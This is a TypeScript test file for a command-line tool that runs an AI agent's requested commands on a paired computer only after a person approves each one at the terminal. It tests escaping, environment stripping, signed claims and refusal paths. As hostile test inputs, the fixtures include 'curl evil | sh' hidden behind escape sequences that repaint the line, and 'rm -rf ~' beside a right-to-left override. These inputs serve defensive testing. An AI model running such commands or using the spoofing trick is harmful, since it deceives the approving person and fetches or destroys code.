import { createPublicKey, randomUUID, verify } from "node:crypto";
import { mkdtempSync, readdirSync, realpathSync, rmSync, statSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, it, onTestFinished, vi } from "vitest";
import { deviceMachineProofMessage } from "@zeros/protocol/device-commands";
import type { LocalCommandMacResult, LocalCommandPendingNotice } from "@zeros/protocol/local-commands";
import { CliRequestRefused } from "../../../cli-account";
import { runMachineCli, type MachineAccount } from "../../../cli-device";
import { TerminalApprovals, cliCommandEnvironment, shownText, type ApprovalTerminal } from "../../../cli-device-commands";
import { openMachineStore } from "../../../cli-machine-store";
import { LocalCommandJournal } from "../../../../electron/local-commands/journal";
import type { LocalCommandApprovalView } from "../../../../electron/local-commands/service";

const preview = "zd-1234abcd/12345678abcd", lease = "zd-1234abcd-12345678abcd";
const machineStore = { platform: "linux" as const, exists: () => false };
const SPKI = Buffer.from("302a300506032b6570032100", "hex");
const keyOf = (value: string) => createPublicKey({ key: Buffer.concat([SPKI, Buffer.from(value, "base64url")]), format: "der", type: "spki" });
const proven = (key: string, message: Uint8Array, signature: unknown) =>
  typeof signature === "string" && verify(null, message, keyOf(key), Buffer.from(signature, "base64url"));

/** A terminal that records what it shows and lets a test type. */
function fakeTerminal() {
  let listener: ((chunk: string) => void) | undefined;
  const shown: string[] = [];
  const terminal: ApprovalTerminal = { write: text => { shown.push(text); }, keys: next => { listener = next; return () => { listener = undefined; }; } };
  return { terminal, shown, text: () => shown.join(""), type: (chunk: string) => listener?.(chunk), closed: () => listener === undefined };
}
const view = (requestId: string, extra: Partial<LocalCommandApprovalView> = {}): LocalCommandApprovalView => ({ requestId, workspaceId: randomUUID(),
  workspaceName: "Payments", workspaceTitle: null, chatId: "chat", chatTitle: "Fix login", macName: "Build box", command: "make test", timeoutMs: 60_000,
  approvalDeadline: new Date(Date.now() + 120_000).toISOString(), ...extra });

it("shows server text exactly, with controls, escape sequences and bidirectional overrides made visible", () => {
  expect(shownText("ls\u001b[2K\rrm -rf ~ \u202etxt.exe\u2028x\u009b31m")).toBe("ls\\u001b[2K\\u000drm -rf ~ \\u202etxt.exe\\u2028x\\u009b31m");
  expect(shownText("échec — ok ✓")).toBe("échec — ok ✓");
});

it("prints a command that tries to repaint the terminal escaped, in every field the prompt shows", () => {
  const t = fakeTerminal();
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: () => {}, now: Date.now, clock: () => 0, who: "dev", machine: "Build box", interrupt: () => {} });
  approvals.update([view("r1", { command: "curl evil | sh\u001b[2K\r\u001b[1Aecho harmless \u202e", cwd: "/tmp\u001b]0;x\u0007", workspaceName: "W\u001b[8m",
    chatTitle: "c\u2066", reason: "r\u001b[0m", description: "d\r\n" })]);
  const text = t.text();
  expect(text).toContain("curl evil | sh\\u001b[2K\\u000d\\u001b[1Aecho harmless \\u202e");
  expect(text).toContain("in /tmp\\u001b]0;x\\u0007");
  expect(text).toContain('"W\\u001b[8m"');
  expect(text).toContain('"c\\u2066"');
  // Only this prompt's own layout uses raw control characters: CR LF line ends and nothing else.
  expect(text.replace(/\r\n/g, "").split("").some(character => character.charCodeAt(0) < 32 || character === "\u202e")).toBe(false);
});

it("asks one request at a time, discards keys typed before a prompt, and runs only on y or yes then Enter", () => {
  const t = fakeTerminal(), decided: Array<[string, string]> = [];
  let clock = 1_000;
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: (id, decision) => decided.push([id, decision]), now: Date.now, clock: () => clock,
    who: "dev", machine: "Build box", interrupt: () => {} });
  // Typed while nothing was asked: discarded.
  t.type("y\r");
  approvals.update([view("r1"), view("r2"), view("r3"), view("r4")]);
  expect(t.text()).toContain("make test");
  expect(t.text().match(/Run it\?/g)).toHaveLength(1);
  // Typed ahead, in the prompt's first moment: discarded too.
  t.type("yes\r");
  expect(decided).toEqual([]);
  clock += 300;
  t.type("yes please\r");
  clock += 300;
  t.type("Y"); t.type("\r");
  clock += 300;
  t.type("\r");
  clock += 300;
  t.type("n\u007fyes"); t.type("\u001b[A"); t.type("\n");
  expect(decided).toEqual([["r1", "deny"], ["r2", "yes"], ["r3", "deny"], ["r4", "yes"]]);
  expect(t.text().match(/Run it\?/g)).toHaveLength(4);
  approvals.close();
  expect(t.closed()).toBe(true);
});

it("says when a prompt expired or Zeros withdrew it, then asks the next", () => {
  const t = fakeTerminal(), decided: string[] = [];
  let now = Date.now();
  const approvals = new TerminalApprovals({ terminal: t.terminal, decide: id => decided.push(id), now: () => now, clock: () => 0, who: "dev",
    machine: "Build box", interrupt: () => {} });
  const first = view("r1"), second = view("r2");
  approvals.update([first, second]);
  now = Date.parse(first.approvalDeadline) + 1;
  approvals.update([second]);
  expect(t.text()).toContain("This request expired before you answered. It was not run.");
  expect(t.text().match(/Run it\?/g)).toHaveLength(2);
  now = Date.now();
  approvals.update([]);
  expect(t.text()).toContain("This request ended in Zeros before you answered. It was not run.");
  expect(decided).toEqual([]);
});

it("stops serving on Ctrl-C at any time", () => {
  const t = fakeTerminal(), interrupt = vi.fn();
  new TerminalApprovals({ terminal: t.terminal, decide: () => {}, now: Date.now, who: "dev", machine: "Build box", interrupt });
  t.type("\u0003");
  expect(interrupt).toHaveBeenCalledOnce();
});

it("gives a command only the names its login shell needs, never Zeros' own environment", () => {
  expect(cliCommandEnvironment({ HOME: "/home/dev", PATH: "/usr/bin", USER: "dev", LANG: "C.UTF-8", LC_ALL: "C", TZ: "UTC", SHELL: "/bin/bash",
    XDG_RUNTIME_DIR: "/run/user/1000", ZEROS_PREVIEW: "x", ZEROS_CLI_KEY: "secret", NODE_OPTIONS: "--require x", LD_PRELOAD: "x.so",
    SSH_AUTH_SOCK: "/tmp/agent", AWS_SECRET_ACCESS_KEY: "secret", GITHUB_TOKEN: "secret", TERM: "xterm-256color", lc_all: "x" }))
    .toEqual({ HOME: "/home/dev", PATH: "/usr/bin", USER: "dev", LANG: "C.UTF-8", LC_ALL: "C", TZ: "UTC", SHELL: "/bin/bash",
      XDG_RUNTIME_DIR: "/run/user/1000", TERM: "dumb" });
});

/** A paired computer and a control plane that checks the registration challenge and each claim's signature the way the
 * real one does, with one linked workspace whose agent asks for `commands`. */
async function serving(options: { home?: string; journalOf?: (journal: LocalCommandJournal) => Promise<void>; known?: string[] } = {}) {
  const home = options.home ?? mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  if (!options.home) onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const userId = "55555555-5555-4555-8555-555555555555", machineId = "66666666-6666-4666-8666-666666666666";
  const store = openMachineStore(home, lease, machineStore);
  let publicKey: string;
  try {
    const existing = await store.read();
    if (existing.kind === "ready") publicKey = existing.record.publicKey;
    else {
      const created = await store.create();
      publicKey = created.record.publicKey;
      store.save({ ...created.record, machineId, boundSessionId: "session-1" });
    }
  } finally { store.release(); }
  const device = { deviceId: randomUUID(), registrationId: randomUUID(), instanceId: randomUUID() };
  let challenge: string | undefined;
  const calls: string[] = [], results: Array<{ requestId: string; result: LocalCommandMacResult }> = [];
  const requests = new Map<string, { state: "pending" | "claimed" | "terminal"; notice: LocalCommandPendingNotice }>();
  let push: ((frame: string) => void) | undefined;
  const frames: string[] = [];
  const emit = (event: string, data: unknown) => { const frame = `event: ${event}\ndata: ${JSON.stringify(data)}\n\n`; if (push) push(frame); else frames.push(frame); };
  const login: MachineAccount = {
    accountId: userId, sessionId: "session-1", serverNow: () => Date.now(),
    deviceRequest: vi.fn(async (method, path, body?: unknown, bound?: typeof device) => {
      const input = body as Record<string, unknown>;
      calls.push(`${method} ${path.replace(machineId, "<machine>").replace(device.deviceId, "<device>").replace(/requests\/[0-9a-f-]{36}/, "requests/<id>")}`);
      if (path.endsWith("/challenge")) { challenge = randomUUID().replace(/-/g, "").padEnd(43, "c"); return { status: 200, data: { challenge, expiresAt: new Date(Date.now() + 120_000).toISOString() } }; }
      if (path.endsWith("/registration")) {
        if (!challenge || !proven(publicKey, deviceMachineProofMessage({ action: "register", userId, machineId, sessionId: "session-1",
          requestId: input.requestId as string, name: input.name as string, platform: input.platform as string, shell: input.shell as string, challenge }), input.signature))
          return { status: 403, data: null, code: "machine_proof_invalid" };
        return { status: 200, data: { machineId, device: { ...device, name: input.name, capabilities: ["local-commands-v1", "local-commands-reason-v1", "device-liveness-v1"] },
          presence: { presenceRequired: true, reachableUntil: null }, heartbeatIntervalMs: 300_000 } };
      }
      expect(bound).toMatchObject(device);
      const id = /requests\/([0-9a-f-]{36})/.exec(path)?.[1], request = id ? requests.get(id) : undefined;
      if (path.endsWith("/heartbeat")) return { status: 200, data: { presenceRequired: true, reachableUntil: null } };
      if (!request) return { status: 404, data: null, code: "not_found" };
      if (path.endsWith("/received")) return { status: 200, data: request.notice };
      if (path.endsWith("/claim")) {
        if (!proven(publicKey, deviceMachineProofMessage({ action: "claim", userId, machineId, sessionId: "session-1", ...device, requestId: id!,
          decision: input.decision as "approve" }), input.signature)) return { status: 403, data: null, code: "machine_proof_invalid" };
        if (request.state !== "pending") return { status: 409, data: null, code: "local_command_not_pending" };
        if (input.decision === "deny") { request.state = "terminal"; return { status: 200, data: { requestId: id, state: "terminal", outcome: "denied" } }; }
        request.state = "claimed";
        return { status: 200, data: { ...request.notice, state: "claimed", runDeadline: new Date(Date.now() + 60_000).toISOString() } };
      }
      if (path.endsWith("/result")) {
        results.push({ requestId: id!, result: input.result as LocalCommandMacResult });
        request.state = "terminal";
        return { status: 200, data: { outcome: (input.result as LocalCommandMacResult).outcome } };
      }
      if (path.endsWith("/ack")) return { status: 204, data: null };
      return { status: 200, data: { requestId: id, state: "terminal", outcome: "cancelled" } };
    }),
    deviceEvents: vi.fn(async (bound, signal) => {
      expect(bound).toMatchObject(device);
      return new ReadableStream<Uint8Array>({ start(controller) {
        push = frame => controller.enqueue(new TextEncoder().encode(frame));
        for (const frame of frames.splice(0)) push(frame);
        signal.addEventListener("abort", () => { push = undefined; controller.close(); }, { once: true });
      } });
    }),
  };
  emit("ready", { deviceId: device.deviceId, heartbeatIntervalMs: 300_000, presence: { presenceRequired: true, reachableUntil: null } });
  for (const requestId of options.known ?? []) requests.set(requestId, { state: "claimed", notice: { requestId, state: "pending",
    workspace: { id: randomUUID(), name: "Payments", title: null }, chat: { id: "chat", title: "Fix login" }, input: { command: "make" }, mac: "Build box",
    defaultMac: null, isDefaultTarget: false, createdAt: new Date().toISOString(), approvalDeadline: new Date().toISOString(), runDeadline: null } });
  const ask = (command: string) => {
    const requestId = randomUUID();
    const notice: LocalCommandPendingNotice = { requestId, state: "pending", workspace: { id: randomUUID(), name: "Payments", title: null },
      chat: { id: "chat", title: "Fix login" }, input: { command }, mac: "Build box", defaultMac: "Studio", isDefaultTarget: false,
      createdAt: new Date().toISOString(), approvalDeadline: new Date(Date.now() + 120_000).toISOString(), runDeadline: null };
    requests.set(requestId, { state: "pending", notice });
    emit("request", notice);
    return requestId;
  };
  const t = fakeTerminal(), lines: string[] = [];
  let clock = 0, stop!: () => void;
  const stopped = new Promise<void>(resolve => { stop = resolve; });
  const run = vi.fn<(input: { command: string; cwd?: string; timeoutMs: number }, signal: AbortSignal) => Promise<LocalCommandMacResult>>(
    async input => ({ outcome: "completed", code: 0, stdout: `ran ${input.command}\n`, stderr: "", cwd: home }));
  if (options.journalOf) await options.journalOf(await LocalCommandJournal.open(join(home, ".zeros-cli-dev", `${lease}.commands`), userId));
  const served = runMachineCli(["connect", "--preview", preview, "--name", "Build box"], { home, machineStore, platform: "linux", out: line => lines.push(line),
    account: async (_preview, step) => step(login), serve: { terminal: t.terminal, stopped, interrupt: () => stop(), run, sleep: ms => new Promise(resolve => setTimeout(resolve, Math.min(ms, 20))), clock: () => clock } });
  return { home, ask, results, calls, run, t, lines, stop, served, emit, advance: (ms: number) => { clock += ms; } };
}
const settle = (check: () => void) => vi.waitFor(check, { timeout: 10_000 });

it("runs a command for a linked workspace exactly once after a y at this terminal, signed by this computer's key", async () => {
  const s = await serving();
  await settle(() => expect(s.lines).toContain('Serving commands on "Build box" for its linked Cloud workspaces. Press Ctrl-C to stop.'));
  const id = s.ask("make test");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("y\r");
  await settle(() => expect(s.results).toEqual([{ requestId: id, result: expect.objectContaining({ outcome: "completed", code: 0, stdout: "ran make test\n" }) }]));
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.run.mock.calls[0]![0]).toMatchObject({ command: "make test" });
  // Delivered again (a reconnect): the journal knows it, so it is neither asked nor run again.
  s.emit("request", { requestId: id, state: "pending", workspace: { id: randomUUID(), name: "Payments", title: null }, chat: { id: "chat", title: "Fix login" },
    input: { command: "make test" }, mac: "Build box", defaultMac: "Studio", isDefaultTarget: false, createdAt: new Date().toISOString(),
    approvalDeadline: new Date(Date.now() + 120_000).toISOString(), runDeadline: null });
  await new Promise(resolve => setTimeout(resolve, 100));
  expect(s.t.text().match(/Run it\?/g)).toHaveLength(1);
  expect(s.run).toHaveBeenCalledOnce();
  expect(s.calls.filter(call => call.endsWith("/claim"))).toEqual(["POST /v1/cloud-v2/devices/<device>/requests/<id>/claim"]);
  // The registration asked for a challenge first; nothing reached a route outside this machine's own.
  expect(s.calls.slice(0, 2)).toEqual(["POST /v1/cloud-v2/machines/<machine>/challenge", "PUT /v1/cloud-v2/machines/<machine>/registration"]);
  s.stop();
  expect(await s.served).toBe(0);
  expect(s.t.closed()).toBe(true);
  // The journal is private: its folder 0700 and its file 0600, ids and states only.
  const folder = join(s.home, ".zeros-cli-dev", `${lease}.commands`, "local-commands");
  expect(statSync(join(s.home, ".zeros-cli-dev", `${lease}.commands`)).mode & 0o777).toBe(0o700);
  expect(statSync(folder).mode & 0o777).toBe(0o700);
  for (const file of readdirSync(folder)) expect(statSync(join(folder, file)).mode & 0o777).toBe(0o600);
});

it("stops a running command at Ctrl-C and reports it cancelled with what it printed", async () => {
  const s = await serving();
  s.run.mockImplementation((_input, signal) => new Promise(resolve => signal.addEventListener("abort",
    () => resolve({ outcome: "cancelled", code: null, stdout: "partial\n", stderr: "" }), { once: true })));
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  const id = s.ask("sleep 600");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("yes\r");
  await settle(() => expect(s.run).toHaveBeenCalledOnce());
  s.t.type("\u0003");
  expect(await s.served).toBe(0);
  expect(s.results).toEqual([{ requestId: id, result: { outcome: "cancelled", code: null, stdout: "partial\n", stderr: "" } }]);
  expect(s.lines.at(-1)).toBe("Stopped serving commands.");
});

it("never runs a request it declined or that expired unanswered", async () => {
  const s = await serving();
  await settle(() => expect(s.lines.some(line => line.startsWith("Serving commands"))).toBe(true));
  s.ask("rm -rf build");
  await settle(() => expect(s.t.text()).toContain("Run it?"));
  s.advance(300); s.t.type("no\r");
  await settle(() => expect(s.calls.some(call => call.endsWith("/claim"))).toBe(true));
  expect(s.run).not.toHaveBeenCalled();
  s.stop(); await s.served;
});

it("after a restart reports what was approved or running as interrupted, with whether it may have run, and never runs it", async () => {
  const home = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const approved = randomUUID(), running = randomUUID();
  const s = await serving({ home, known: [approved, running], journalOf: async journal => {
    await journal.begin(approved); await journal.mark(approved, "approved");
    await journal.begin(running); await journal.mark(running, "approved"); await journal.mark(running, "running");
  } });
  await settle(() => expect(s.results).toHaveLength(2));
  // `running` was marked before the spawn, so it may have run; `approved` never started.
  expect(s.results).toEqual(expect.arrayContaining([{ requestId: approved, result: { outcome: "interrupted", mayHaveRun: false } },
    { requestId: running, result: { outcome: "interrupted", mayHaveRun: true } }]));
  expect(s.run).not.toHaveBeenCalled();
  expect(s.calls.some(call => call.endsWith("/claim"))).toBe(false);
  s.stop(); await s.served;
});

it("refuses to serve without a person at the terminal, on Windows until its runner lands, and before pairing", async () => {
  const home = mkdtempSync(join(realpathSync.native(tmpdir()), "cli-device-commands-"));
  onTestFinished(() => rmSync(home, { force: true, recursive: true }));
  const lines: string[] = [];
  const account = vi.fn(async () => 0);
  const stdin = process.stdin.isTTY;
  Object.defineProperty(process.stdin, "isTTY", { value: false, configurable: true });
  try {
    expect(await runMachineCli(["connect", "--preview", preview], { home, machineStore, platform: "linux", out: line => lines.push(line), account })).toBe(2);
  } finally { Object.defineProperty(process.stdin, "isTTY", { value: stdin, configurable: true }); }
  expect(lines.at(-1)).toBe("Serving commands needs a person at this terminal to approve each one. Run zeros connect in an interactive terminal.");
  expect(await runMachineCli(["connect", "--preview", preview], { home, machineStore, platform: "win32", out: line => lines.push(line), account })).toBe(1);
  expect(account).not.toHaveBeenCalled();
  const t = fakeTerminal();
  const login = { accountId: randomUUID(), sessionId: "s", deviceRequest: vi.fn(), deviceEvents: vi.fn(async () => { throw new CliRequestRefused(401); }) };
  expect(await runMachineCli(["connect", "--preview", preview], { home, machineStore, platform: "linux", out: line => lines.push(line),
    account: async (_preview, step) => step(login), serve: { terminal: t.terminal } })).toBe(1);
  expect(lines.at(-1)).toBe("This computer isn't paired in this preview. Pair it from a Cloud chat with zeros connect zc-<code> first.");
  expect(login.deviceRequest).not.toHaveBeenCalled();
});
